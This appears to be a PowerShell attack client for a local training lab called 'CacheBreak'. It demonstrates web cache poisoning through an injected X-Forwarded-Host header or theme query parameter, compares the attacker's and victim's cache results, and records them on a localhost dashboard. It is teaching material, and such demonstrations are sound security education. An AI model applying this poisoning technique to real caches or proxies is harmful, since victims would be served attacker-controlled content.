[CmdletBinding()]
param(
    [ValidateSet("HEADER", "QUERY")]
    [string]$Type,
    [ValidateSet("VULNERABLE", "SECURE")]
    [string]$Mode,
    [string]$Value
)

$ErrorActionPreference = "Stop"
$Dashboard = "http://127.0.0.1:8082"
$Proxy = "http://127.0.0.1:8080"

function Read-Choice {
    param([string]$Title, [string[]]$Choices)
    Write-Host "`n$Title" -ForegroundColor Cyan
    for ($i = 0; $i -lt $Choices.Count; $i++) {
        Write-Host ("  {0}. {1}" -f ($i + 1), $Choices[$i])
    }
    while ($true) {
        $answer = Read-Host "Choose"
        $number = 0
        if ([int]::TryParse($answer, [ref]$number) -and $number -ge 1 -and $number -le $Choices.Count) {
            return $Choices[$number - 1]
        }
        Write-Host "Invalid choice. Try again." -ForegroundColor Yellow
    }
}

function Get-ApiData {
    param([string]$Uri)
    $response = Invoke-RestMethod -Uri $Uri -Method GET -TimeoutSec 5
    if ($null -eq $response -or $response.success -ne $true) {
        throw "API request failed: $Uri"
    }
    return $response.data
}

function Send-ProxyRequest {
    param(
        [string]$Uri,
        [hashtable]$Headers
    )
    if ($Headers) {
        $response = Invoke-WebRequest -Uri $Uri -Method GET -Headers $Headers -UseBasicParsing -TimeoutSec 10
    }
    else {
        $response = Invoke-WebRequest -Uri $Uri -Method GET -UseBasicParsing -TimeoutSec 10
    }

    $cacheStatus = [string]$response.Headers["X-Cache-Status"]
    if ($cacheStatus -notin @("HIT", "MISS")) {
        throw "Proxy did not return a cache decision. Received: '$cacheStatus'."
    }

    return [PSCustomObject]@{
        HttpStatus = [int]$response.StatusCode
        CacheStatus = $cacheStatus
        Body = [string]$response.Content
    }
}

Write-Host "`n=========================================" -ForegroundColor DarkCyan
Write-Host "       CACHEBREAK RED TEAM CONSOLE       " -ForegroundColor Cyan
Write-Host "       Independent HTTP Attack Client   " -ForegroundColor DarkCyan
Write-Host "=========================================" -ForegroundColor DarkCyan

# Validate the live application before doing anything.
$health = Get-ApiData "$Dashboard/api/health"
if ($health.dashboard -ne "UP" -or $health.origin -ne "UP" -or $health.proxy -ne "UP") {
    throw "CacheBreak is not fully healthy. Start it with: cachebreak"
}

if (!$Type) {
    $Type = Read-Choice "Select attack scenario" @("HEADER", "QUERY")
}
if (!$Mode) {
    $Mode = Read-Choice "Select security mode" @("VULNERABLE", "SECURE")
}
if ([string]::IsNullOrWhiteSpace($Value)) {
    if ($Type -eq "HEADER") {
        $Value = Read-Host "Attacker X-Forwarded-Host value (example: attacker.example)"
    }
    else {
        $Value = Read-Host "Attacker theme value (example: attacker-theme)"
    }
}
if ([string]::IsNullOrWhiteSpace($Value) -or $Value.Length -gt 200 -or $Value.Contains("`r") -or $Value.Contains("`n")) {
    throw "Attack value must contain 1–200 characters and no line breaks."
}

$Path = if ($Type -eq "HEADER") { "/reflect" } else { "/reflect-query" }
$RunId = ([Guid]::NewGuid().ToString("N")).Substring(0, 12)

Write-Host "`n[1/6] Setting security mode to $Mode..." -ForegroundColor Cyan
$modeBody = @{ mode = $Mode } | ConvertTo-Json -Compress
$modeResult = Invoke-RestMethod -Uri "$Dashboard/api/mode" -Method POST `
    -ContentType "application/json" -Body $modeBody -TimeoutSec 5
if ($modeResult.success -ne $true) { throw "Could not set security mode." }

Write-Host "[2/6] Clearing cache for an isolated run..." -ForegroundColor Cyan
$clearResult = Invoke-RestMethod -Uri "$Dashboard/api/cache/clear" -Method POST -TimeoutSec 5
if ($clearResult.success -ne $true) { throw "Could not clear cache." }

Write-Host "[3/6] Capturing timeline baseline..." -ForegroundColor Cyan
$beforeEvents = @(Get-ApiData "$Dashboard/api/timeline")
$beforeCount = $beforeEvents.Count

if ($Type -eq "HEADER") {
    $attackerUri = "$Proxy$Path"
    $victimUri = "$Proxy$Path"
    $attackerHeaders = @{ "X-Forwarded-Host" = $Value }
}
else {
    $encodedValue = [Uri]::EscapeDataString($Value)
    $attackerUri = "$Proxy$Path`?theme=$encodedValue"
    $victimUri = "$Proxy$Path"
    $attackerHeaders = $null
}

Write-Host "[4/6] Sending independent Attacker HTTP request..." -ForegroundColor Cyan
$attacker = Send-ProxyRequest -Uri $attackerUri -Headers $attackerHeaders

Write-Host "[5/6] Sending independent Victim HTTP request..." -ForegroundColor Cyan
$victim = Send-ProxyRequest -Uri $victimUri -Headers $null

Write-Host "[6/6] Reading backend timeline and registering the measured result..." -ForegroundColor Cyan
$afterEvents = @(Get-ApiData "$Dashboard/api/timeline")
$newEvents = @($afterEvents | Select-Object -Skip $beforeCount)
$decisions = @(
    $newEvents | Where-Object {
        $_.path -eq $Path -and $_.type -in @("CACHE_HIT", "CACHE_MISS")
    }
)

if ($decisions.Count -lt 2) {
    throw "Could not correlate both requests with CacheService timeline events. No result was registered."
}

$attackerKey = [string]$decisions[0].cacheKey
$victimKey = [string]$decisions[1].cacheKey
$sameKey = ($attackerKey -eq $victimKey)
$victimContainsAttackerValue = $victim.Body.Contains($Value)

$attackSuccessful = (
    $Mode -eq "VULNERABLE" -and
    $attacker.CacheStatus -eq "MISS" -and
    $victim.CacheStatus -eq "HIT" -and
    $sameKey -and
    $victimContainsAttackerValue
)

# Form encoding keeps response bodies, spaces and special characters safe over HTTP.
$form = [ordered]@{
    runId = $RunId
    attackType = $Type
    mode = $Mode
    attackerValue = $Value
    attackerHttpStatus = [string]$attacker.HttpStatus
    victimHttpStatus = [string]$victim.HttpStatus
    attackerCacheStatus = $attacker.CacheStatus
    victimCacheStatus = $victim.CacheStatus
    attackerCacheKey = $attackerKey
    victimCacheKey = $victimKey
    attackerResponse = $attacker.Body
    victimResponse = $victim.Body
}
$formBody = (($form.GetEnumerator() | ForEach-Object {
    [Uri]::EscapeDataString([string]$_.Key) + "=" + [Uri]::EscapeDataString([string]$_.Value)
}) -join "&")

$registered = Invoke-RestMethod -Uri "$Dashboard/api/attack/runs" -Method POST `
    -ContentType "application/x-www-form-urlencoded; charset=utf-8" `
    -Body $formBody -TimeoutSec 5

if ($registered.success -ne $true) {
    throw "The proxy requests completed, but the Dashboard did not accept the run record."
}

Write-Host "`n========== LIVE ATTACK RESULT ==========" -ForegroundColor Cyan
[PSCustomObject]@{
    RunId = $RunId
    Scenario = $Type
    Mode = $Mode
    Attacker = "HTTP $($attacker.HttpStatus) / $($attacker.CacheStatus)"
    Victim = "HTTP $($victim.HttpStatus) / $($victim.CacheStatus)"
    CacheKeysMatch = $sameKey
    VictimContainsAttackerValue = $victimContainsAttackerValue
    AttackSuccessful = $attackSuccessful
} | Format-List

Write-Host "Dashboard result registered. Open the Attack page; it refreshes automatically:" -ForegroundColor Green
Write-Host "$Dashboard/#sim" -ForegroundColor Cyan
Write-Host "Run ID: $RunId"
